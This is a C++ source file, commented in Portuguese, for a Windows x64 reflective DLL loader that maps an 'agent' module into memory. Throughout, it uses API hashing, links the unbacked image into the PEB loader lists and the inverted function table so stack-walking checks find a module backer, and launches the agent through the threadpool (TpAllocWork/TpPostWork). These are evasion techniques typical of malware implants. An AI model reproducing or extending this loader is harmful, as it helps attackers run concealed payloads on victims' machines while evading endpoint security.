// language: C++, file: module_loader.cpp, target: Windows 10/11 x64
// Carregador de DLL em memoria (reflective load) para modulos assinados por
// tenant e para o agente. W^X: aloca RW, escreve, VirtualProtect para RX.
// Inicio do agente pelo threadpool (TpAllocWork/TpPostWork) com fallback
// CreateThread registrado como degradacao.

#include "module_loader.h"
#include "module_link.h"
#include "api_hash.h"

#include <windows.h>

#include <cstring>
#include <string>
#include <vector>

namespace {

// Nomes de API set nao existem como arquivo: o loader do Windows resolve por
// redirecionamento interno. Aqui a tabela e pequena e cobre o que sai de um
// build MinGW/MSVC comum.
const char* dll_real(const char* nome) {
    if (!nome) return nullptr;
    if (_stricmp(nome, "api-ms-win-crt-runtime-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-heap-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-string-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-stdio-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-convert-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-math-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-locale-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-time-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-environment-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-filesystem-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-utility-l1-1-0.dll") == 0 ||
        _stricmp(nome, "api-ms-win-crt-private-l1-1-0.dll") == 0) {
        return "ucrtbase.dll";
    }
    if (strstr(nome, "api-ms-win-") == nome) {
        if (strstr(nome, "-security-") || strstr(nome, "-crypto-")) {
            return "advapi32.dll";
        }
        return "kernel32.dll";
    }
    if (_stricmp(nome, "msvcrt.dll") == 0) return "msvcrt.dll";
    return nome;
}

bool apply_relocations(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!dir.VirtualAddress || !dir.Size) return true;
    const auto delta = reinterpret_cast<ULONG_PTR>(image) - nt->OptionalHeader.ImageBase;
    auto bloco = reinterpret_cast<PIMAGE_BASE_RELOCATION>(image + dir.VirtualAddress);
    const auto fim = image + dir.VirtualAddress + dir.Size;
    while (reinterpret_cast<unsigned char*>(bloco) < fim &&
           bloco->SizeOfBlock >= sizeof(IMAGE_BASE_RELOCATION)) {
        const DWORD total = (bloco->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        auto item = reinterpret_cast<WORD*>(bloco + 1);
        for (DWORD i = 0; i < total; ++i) {
            const WORD tipo = item[i] >> 12;
            const WORD offset = item[i] & 0x0FFF;
            auto alvo = reinterpret_cast<ULONG_PTR*>(image + bloco->VirtualAddress + offset);
            if (tipo == IMAGE_REL_BASED_DIR64) {
                *alvo += delta;
            } else if (tipo == IMAGE_REL_BASED_HIGHLOW) {
                *reinterpret_cast<DWORD*>(alvo) += static_cast<DWORD>(delta);
            } else if (tipo != IMAGE_REL_BASED_ABSOLUTE) {
                return false;
            }
        }
        bloco = reinterpret_cast<PIMAGE_BASE_RELOCATION>(
            reinterpret_cast<unsigned char*>(bloco) + bloco->SizeOfBlock);
    }
    return true;
}

bool resolve_imports(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!dir.VirtualAddress) return true;
    auto descritor = reinterpret_cast<PIMAGE_IMPORT_DESCRIPTOR>(image + dir.VirtualAddress);
    for (; descritor->Name; ++descritor) {
        const char* bruto = reinterpret_cast<const char*>(image + descritor->Name);
        HMODULE modulo = api_hash::load_library_a(dll_real(bruto));
        if (!modulo) return false;
        const DWORD indice = descritor->OriginalFirstThunk ? descritor->OriginalFirstThunk
                                                           : descritor->FirstThunk;
        auto lookup = reinterpret_cast<PIMAGE_THUNK_DATA64>(image + indice);
        auto tabela = reinterpret_cast<PIMAGE_THUNK_DATA64>(image + descritor->FirstThunk);
        for (; lookup->u1.AddressOfData; ++lookup, ++tabela) {
            FARPROC funcao = nullptr;
            if (lookup->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                funcao = api_hash::get_proc(
                    modulo, reinterpret_cast<LPCSTR>(lookup->u1.Ordinal & 0xFFFF));
            } else {
                auto nome = reinterpret_cast<PIMAGE_IMPORT_BY_NAME>(
                    image + lookup->u1.AddressOfData);
                funcao = api_hash::get_proc(
                    modulo, reinterpret_cast<LPCSTR>(nome->Name));
            }
            if (!funcao) return false;
            tabela->u1.Function = reinterpret_cast<ULONG_PTR>(funcao);
        }
    }
    return true;
}

void protect_sections(unsigned char* image, const IMAGE_NT_HEADERS64* nt) {
    auto secao = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++secao) {
        if (!secao->Misc.VirtualSize) continue;
        const DWORD flags = secao->Characteristics;
        DWORD protecao = PAGE_READONLY;
        if (flags & IMAGE_SCN_MEM_EXECUTE) {
            // Nunca RWX; seção executável vira RX depois da escrita.
            protecao = PAGE_EXECUTE_READ;
        } else if (flags & IMAGE_SCN_MEM_WRITE) {
            protecao = PAGE_READWRITE;
        }
        DWORD anterior = 0;
        api_hash::va_protect(image + secao->VirtualAddress, secao->Misc.VirtualSize,
                             protecao, &anterior);
    }
}

void* export_address(unsigned char* image, const IMAGE_NT_HEADERS64* nt, const char* nome) {
    const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress) return nullptr;
    auto exports = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(image + dir.VirtualAddress);
    auto nomes = reinterpret_cast<DWORD*>(image + exports->AddressOfNames);
    auto funcoes = reinterpret_cast<DWORD*>(image + exports->AddressOfFunctions);
    auto ordinais = reinterpret_cast<WORD*>(image + exports->AddressOfNameOrdinals);
    for (DWORD i = 0; i < exports->NumberOfNames; ++i) {
        const char* candidato = reinterpret_cast<const char*>(image + nomes[i]);
        if (std::strcmp(candidato, nome) == 0) {
            return image + funcoes[ordinais[i]];
        }
    }
    return nullptr;
}

// Diario do loader: uma linha por etapa em %TEMP%\2p-loader.log.
// Tambem habilitado no FINALIZAD0 offline: o E2 precisa da evidencia de
// TpAllocWork/TpPostWork no log, nao so no STAGE1.
void loader_log(const char* message) {
    wchar_t temp[MAX_PATH] = {};
    if (GetTempPathW(MAX_PATH, temp) == 0) return;
    std::wstring path = std::wstring(temp) + L"2p-loader.log";
    HANDLE file = CreateFileW(path.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ,
                              nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    SYSTEMTIME now = {};
    GetLocalTime(&now);
    char line[512] = {};
    const int written = wsprintfA(line, "[%02d:%02d:%02d] %s\r\n", now.wHour,
                                  now.wMinute, now.wSecond, message);
    DWORD put = 0;
    if (written > 0) WriteFile(file, line, static_cast<DWORD>(written), &put, nullptr);
    CloseHandle(file);
}

struct mapped_image {
    unsigned char* base = nullptr;
    const IMAGE_NT_HEADERS64* nt = nullptr;
    void* fn = nullptr;
};

bool map_image(const std::vector<unsigned char>& image,
               const std::string& export_name,
               mapped_image& out, std::string& error) {
    if (image.size() < sizeof(IMAGE_DOS_HEADER)) {
        error = "imagem curta";
        return false;
    }
    auto dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(image.data());
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        static_cast<size_t>(dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > image.size()) {
        error = "sem cabecalho PE";
        return false;
    }
    auto nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(image.data() + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        error = "PE invalido (x64 esperado)";
        return false;
    }
    if (!(nt->FileHeader.Characteristics & IMAGE_FILE_DLL)) {
        error = "imagem nao e DLL";
        return false;
    }

    const DWORD tamanho = nt->OptionalHeader.SizeOfImage;
    if (!tamanho || nt->OptionalHeader.SizeOfHeaders > tamanho) {
        error = "SizeOfImage invalido";
        return false;
    }
    // W^X: RW primeiro; protecoes finais (RX/RW/RO) sao aplicadas depois.
    auto base = static_cast<unsigned char*>(
        api_hash::va_alloc(nullptr, tamanho, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
    if (!base) {
        error = "VirtualAlloc falhou";
        return false;
    }
    std::memcpy(base, image.data(), nt->OptionalHeader.SizeOfHeaders);

    auto secao = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++secao) {
        if (!secao->SizeOfRawData) continue;
        if (secao->PointerToRawData + secao->SizeOfRawData > image.size() ||
            secao->VirtualAddress + secao->SizeOfRawData > tamanho) {
            error = "secao fora da imagem";
            return false;
        }
        std::memcpy(base + secao->VirtualAddress, image.data() + secao->PointerToRawData,
                    secao->SizeOfRawData);
    }

    if (!apply_relocations(base, const_cast<IMAGE_NT_HEADERS64*>(nt))) {
        error = "reloc falhou";
        return false;
    }
    if (!resolve_imports(base, const_cast<IMAGE_NT_HEADERS64*>(nt))) {
        error = "import falhou";
        return false;
    }
    protect_sections(base, nt);
    api_hash::flush_instruction_cache(GetCurrentProcess(), base, tamanho);

    // Registra a imagem no PEB para os frames de chamador terem backer
    // (RtlPcToFileHeader resolve). 2P_MODULE_LINK=0 desliga para comparar.
    wchar_t link_flag[8] = {};
    const bool ligar = GetEnvironmentVariableW(L"2P_MODULE_LINK", link_flag, 8) == 0 ||
                       link_flag[0] != L'0';
    if (ligar) {
        link_module_into_peb(base, nt->OptionalHeader.SizeOfImage, L"2p-module.dll");
    }
    {
        wchar_t idx_flag[8] = {};
        if (GetEnvironmentVariableW(L"2P_LDR_INDEX", idx_flag, 8) > 0 && idx_flag[0] == L'1') {
            link_module_into_index(base, nt->OptionalHeader.SizeOfImage, L"2p-module.dll");
        }
    }

    {
        // SEH/unwind do modulo mapeado: registra o .pdata no dynamic function
        // table (RtlAddFunctionTable); a inverted table e' outro layer.
        const auto& exc = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
        if (exc.VirtualAddress && exc.Size) {
            using add_fn = BOOLEAN(NTAPI*)(void*, DWORD, unsigned long long);
            auto add = reinterpret_cast<add_fn>(
                api_hash::resolve(api_hash::H_RtlAddFunctionTable));
            if (add) {
                add(reinterpret_cast<BYTE*>(base) + exc.VirtualAddress, exc.Size / 12,
                    reinterpret_cast<unsigned long long>(base));
            }
        }
    }

    {
        wchar_t inv_flag[8] = {};
        if (GetEnvironmentVariableW(L"2P_INV_TABLE", inv_flag, 8) == 0 || inv_flag[0] != L'0') {
            register_inverted_function_table(base, nt->OptionalHeader.SizeOfImage,
                                             L"2p-module.dll");
        }
    }

    // DllMain(DLL_PROCESS_ATTACH) quando existir.
    if (nt->OptionalHeader.AddressOfEntryPoint) {
        using dllmain_fn = BOOL(WINAPI*)(HINSTANCE, DWORD, LPVOID);
        auto dllmain = reinterpret_cast<dllmain_fn>(base + nt->OptionalHeader.AddressOfEntryPoint);
        dllmain(reinterpret_cast<HINSTANCE>(base), DLL_PROCESS_ATTACH, nullptr);
    }

    void* funcao = export_address(base, nt, export_name.c_str());
    if (!funcao) {
        error = "export ausente: " + export_name;
        return false;
    }
    out.base = base;
    out.nt = nt;
    out.fn = funcao;
    return true;
}

struct start_ctx {
    void* fn;
};

void NTAPI tp_callback(void*, void* context, void*) {
    auto* c = static_cast<start_ctx*>(context);
    if (c && c->fn) reinterpret_cast<int(*)()>(c->fn)();
}

DWORD WINAPI fallback_thread(void* context) {
    auto* c = static_cast<start_ctx*>(context);
    if (c && c->fn) reinterpret_cast<int(*)()>(c->fn)();
    return 0;
}

bool launch_async(void* fn) {
    using tp_alloc_fn = LONG (NTAPI*)(void**, void (NTAPI*)(void*, void*, void*), void*, void*);
    using tp_post_fn = void (NTAPI*)(void*);
    auto alloc = reinterpret_cast<tp_alloc_fn>(api_hash::resolve(api_hash::H_TpAllocWork));
    auto post = reinterpret_cast<tp_post_fn>(api_hash::resolve(api_hash::H_TpPostWork));
    for (int attempt = 1; attempt <= 2; ++attempt) {
        if (!alloc || !post) break;
        auto* ctx = static_cast<start_ctx*>(
            api_hash::va_alloc(nullptr, sizeof(start_ctx), MEM_COMMIT | MEM_RESERVE,
                               PAGE_READWRITE));
        if (!ctx) continue;
        ctx->fn = fn;
        void* work = nullptr;
        if (alloc(&work, tp_callback, ctx, nullptr) == 0 && work) {
            post(work);
            loader_log("map: agente iniciado por TpAllocWork/TpPostWork");
            return true;
        }
    }
    auto* ctx = static_cast<start_ctx*>(
        api_hash::va_alloc(nullptr, sizeof(start_ctx), MEM_COMMIT | MEM_RESERVE,
                           PAGE_READWRITE));
    if (ctx) {
        ctx->fn = fn;
        HANDLE thread = api_hash::create_thread(nullptr, 0, fallback_thread, ctx, 0, nullptr);
        if (thread) {
            loader_log("map: threadpool falhou; fallback CreateThread (degradacao)");
            return true;
        }
    }
    return false;
}

}  // namespace

module_result load_module_image(const std::vector<unsigned char>& image,
                                const std::string& export_name) {
    module_result resultado;
    mapped_image m;
    if (!map_image(image, export_name, m, resultado.error)) {
        return resultado;
    }

    // A export escreve a saida num buffer do chamador.
    std::vector<char> saida(64 * 1024, '\0');
    using module_fn = int(*)(char*, int);
    const int retorno = reinterpret_cast<module_fn>(m.fn)(saida.data(),
                                                          static_cast<int>(saida.size() - 1));
    saida.back() = '\0';
    resultado.ok = retorno == 0;
    if (!resultado.ok) {
        resultado.error = "modulo retornou " + std::to_string(retorno);
        return resultado;
    }
    resultado.output.assign(saida.data());
    return resultado;
}

module_result start_module_image(const std::vector<unsigned char>& image,
                                 const std::string& export_name) {
    module_result resultado;
    mapped_image m;
    if (!map_image(image, export_name, m, resultado.error)) {
        return resultado;
    }
    if (!launch_async(m.fn)) {
        resultado.error = "threadpool e CreateThread falharam";
        return resultado;
    }
    resultado.ok = true;
    return resultado;
}
